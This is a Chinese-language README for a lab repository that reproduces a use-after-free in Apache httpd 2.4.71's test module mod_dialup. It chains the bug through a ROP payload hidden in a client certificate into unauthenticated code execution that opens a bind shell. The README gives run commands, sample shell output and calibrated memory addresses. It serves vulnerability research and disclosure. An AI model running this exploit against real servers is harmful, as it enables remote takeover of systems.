# Apache httpd mod_dialup UAF → 未授权 RCE（lab）

本仓库在 Docker 中复现 Apache httpd 2.4.71 上 **stock `modules/test/mod_dialup.c`** 的
SUSPENDED 请求 UAF，并通过客户端证书扩展中的 fake request/filter/JOP-ROP 链完成
TLS+h2 未授权代码执行：payload 以 `www-data` 启动 bind shell，PoC 连接后得到交互式 shell。

> 该问题在最新发布 2.4.72 与 trunk 中仍未修复，但 Apache `SECURITY.md` 明确把
> `modules/test`（含 `mod_dialup`）列为 out of scope；因此它是 **0day 级的技术发现**，
> 不是可获得 Apache CVE 的安全漏洞。详见 `blog.md` 的判定说明。

## 快速开始

```bash
./run.sh
```

`run.sh` 只构建镜像并启动漏洞环境（`setarch -R` + `MALLOC_ARENA_MAX=1`），发布
`127.0.0.1:8443`（https/h2）和 `127.0.0.1:4444`（bind shell），并把 RCE 客户端证书导出到
`client-certs/`。它不会自动执行 PoC。然后运行：

```bash
python3 poc.py --target 127.0.0.1:8443
```

PoC 触发 UAF，payload 在容器内执行 `/usr/bin/python3 /opt/poc/shell.py` 启动 bind shell；
PoC 随后连接 `127.0.0.1:4444` 并转入交互式 shell：

```
[*] target 127.0.0.1:8443, payload E=f4a87d555555
...
[+] shell connected; type commands, Ctrl-D / exit to quit
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ uname -a
Linux ... x86_64 GNU/Linux
$ exit
```

停止/重置环境：

```bash
./run.sh stop
```

> 本机没有 `python` 别名时使用 `python3`；PoC 需要 Python 3 的 `h2` 模块。
> 若当前激活的 venv 没有 `h2`，`run.sh` 会自动选择带 `h2` 的解释器（通常是
> `/usr/bin/python3`）并在输出中打印完整命令；也可以在 venv 中执行
> `python3 -m pip install h2`。

## 目录

| 路径 | 说明 |
|---|---|
| `Dockerfile` | Debian 12 + httpd 2.4.71 + APR 1.7.5/APR-util 1.6.3 + mod_dialup_probe + payload 证书 |
| `run.sh` | build / start vulnerable httpd / export client cert（不跑 PoC） |
| `poc.py` | 仓库根目录的入口（symlink → `poc/poc.py`），支持 `--target` |
| `poc/poc.py` | TLS+h2 客户端：victim + tiling spray + PING，然后连接 bind shell 并转发 stdio |
| `poc/shell.py` | payload 启动的 bind shell（0.0.0.0:4444，`/bin/sh -i`） |
| `poc/gen_payload.py` | 生成证书扩展内的 fake request/pool/bucket/filter/JOP-ROP payload |
| `poc/mod_dialup_probe.c` | stock mod_dialup + stderr 打印 |
| `poc/apr_alog_patch.py` | 构建期 APR 分配日志补丁（与验证镜像一致） |
| `tls/` | 固定 lab CA/server/client 密钥与证书；固定尺寸保证 payload 基址跨构建稳定 |
| `client-certs/` | run.sh 从镜像导出的客户端证书/私钥（运行时产物） |
| `config/httpd.conf` | H2StreamTimeout 2 / LimitRequestFields 2000 / TLS vhost / ModemStandard |
| `evidence/rce_proof.txt` | 早期 proof 变体（`id/uname` 写文件）的 RCE 证据 |
| `docs/research-log.md` | 完整实验记录（两个 CVE 的负结果、审计、调试） |
| `docs/commit-diff.md` | 两个 CVE 的 commit/diff 分析 |
| `docs/original-readme.md` | 原始项目 README（CVE 复现报告） |
| `blog.md` | 深入分析：影响、commit/diff、漏洞利用、0day 判定 |

## 前提与边界

- 目标必须显式加载 `mod_dialup` 并配置 `ModemStandard`（默认不构建/不加载）。
- RCE 依赖 `MALLOC_ARENA_MAX=1`、`H2StreamTimeout 2`、`LimitRequestFields 2000`、
  ASLR off（`setarch -R`）、lab CA 签发的客户端证书；裸 UAF（远程 DoS）只需模块与配置。
- 最终镜像的 payload 基址为 `E=0x5555557da8f4`、`LIBC=0x7ffff7cdf000`、
  `system=0x7ffff7d2b490`、`v-pad=3608`；`tls/` 固定了证书/密钥尺寸，跨重建保持稳定。
  更换 base/build/配置后需按 `blog.md` §5.4 重新校准。
- `tls/` 中的 CA/服务器/客户端私钥仅用于本地 lab，不要用于任何真实环境。
- `setarch -R` 需要 `--security-opt seccomp=unconfined`（`run.sh` 已处理）。
